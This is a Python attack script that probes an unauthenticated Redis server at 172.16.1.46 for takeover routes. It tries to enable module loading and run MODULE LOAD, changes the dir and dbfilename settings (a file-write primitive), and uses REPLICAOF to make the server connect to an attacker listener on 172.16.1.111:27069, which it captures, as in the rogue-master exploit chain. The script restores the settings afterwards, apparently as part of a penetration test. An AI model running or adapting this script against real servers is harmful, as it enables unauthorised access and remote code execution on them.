import socket, ssl, time, threading

def enc(*parts):
    o = b'*%d\r\n' % len(parts)
    for p in parts:
        if isinstance(p, str): p = p.encode()
        elif isinstance(p, int): p = str(p).encode()
        o += b'$%d\r\n' % len(p) + p + b'\r\n'
    return o

class R:
    def __init__(self, host, port, use_tls=False, sni=None, tmo=6):
        s = socket.create_connection((host, port), tmo)
        if use_tls:
            ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=sni or host)
        s.settimeout(tmo); self.s = s; self.f = s.makefile('rb')
    def cmd(self, *parts):
        try:
            self.s.sendall(enc(*parts)); return self.rd()
        except Exception as e:
            return 'ERR ' + repr(e)
    def rd(self):
        try: line = self.f.readline()
        except Exception as e: return 'ERR ' + repr(e)
        if not line: return 'EOF'
        t = line[:1]; rest = line[1:].strip()
        if t == b'+': return rest.decode('utf8','replace')
        if t == b'-': return 'ERR:' + rest.decode('utf8','replace')
        if t == b':': return int(rest)
        if t == b'$':
            n = int(rest)
            if n < 0: return None
            return self.f.read(n+2)[:n]
        if t == b'*':
            n = int(rest)
            if n < 0: return None
            return [self.rd() for _ in range(n)]
        return line
    def close(self):
        try: self.f.close(); self.s.close()
        except: pass

def s2(x, n=240):
    if isinstance(x, bytes): x = x.decode('utf8','replace')
    elif isinstance(x, list): x = '[%s]' % ', '.join(s2(i, 60) for i in x[:20])
    else: x = str(x)
    return x.replace('\r',' ').replace('\n',' | ')[:n]

# ---- listener for REPLICAOF SSRF test ----
captured = []
def listener(port, dur=12):
    srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.settimeout(dur)
    srv.bind(('0.0.0.0', port)); srv.listen(4)
    t0 = time.time()
    while time.time() - t0 < dur:
        try:
            c, a = srv.accept()
        except Exception:
            break
        c.settimeout(2)
        data = b''
        try:
            while True:
                d = c.recv(4096)
                if not d: break
                data += d
                if len(data) > 3000: break
        except Exception:
            pass
        captured.append((a, data[:500]))
        c.close()
    srv.close()

th = threading.Thread(target=listener, args=(27069, 14), daemon=True)
th.start()
time.sleep(1)

r = R('172.16.1.46', 6379)
print('== baseline ==')
print('GET enable-module-command', s2(r.cmd('CONFIG','GET','enable-module-command')))
print('MODULE LOAD (before)', s2(r.cmd('MODULE','LOAD','/tmp/no_such_27069.so'), 300))

print('== try CONFIG SET enable-module-command yes ==')
print('SET', s2(r.cmd('CONFIG','SET','enable-module-command','yes'), 300))
print('GET', s2(r.cmd('CONFIG','GET','enable-module-command')))
print('MODULE LOAD (after)', s2(r.cmd('MODULE','LOAD','/tmp/no_such_27069.so'), 300))
print('restore SET no', s2(r.cmd('CONFIG','SET','enable-module-command','no'), 200))
print('GET', s2(r.cmd('CONFIG','GET','enable-module-command')))

print('== CONFIG SET dir/dbfilename test ==')
print('current', s2(r.cmd('CONFIG','GET','dir')), s2(r.cmd('CONFIG','GET','dbfilename')))
print('SET dir /tmp', s2(r.cmd('CONFIG','SET','dir','/tmp'), 200))
print('SET dbfilename t27069.rdb', s2(r.cmd('CONFIG','SET','dbfilename','t27069.rdb'), 200))
print('GET dir', s2(r.cmd('CONFIG','GET','dir')), s2(r.cmd('CONFIG','GET','dbfilename')))
print('SET dir /data', s2(r.cmd('CONFIG','SET','dir','/data'), 200))
print('SET dbfilename dump.rdb', s2(r.cmd('CONFIG','SET','dbfilename','dump.rdb'), 200))
print('restored', s2(r.cmd('CONFIG','GET','dir')), s2(r.cmd('CONFIG','GET','dbfilename')))

print('== REPLICAOF SSRF test -> 172.16.1.111:27069 ==')
print('INFO repl before', s2(r.cmd('INFO','replication'), 260))
print('REPLICAOF resp', s2(r.cmd('REPLICAOF','172.16.1.111','27069'), 300))
time.sleep(6)
print('INFO repl during', s2(r.cmd('INFO','replication'), 300))
print('REPLICAOF NO ONE', s2(r.cmd('REPLICAOF','NO','ONE'), 200))
time.sleep(2)
print('INFO repl after', s2(r.cmd('INFO','replication'), 300))
print('SSRF_CAPTURED n=%d' % len(captured))
for a, d in captured:
    print('  FROM', a[0], a[1], 'DATA', repr(d[:300]))
r.close()
th.join(timeout=1)
print('DONE_PHASE2')
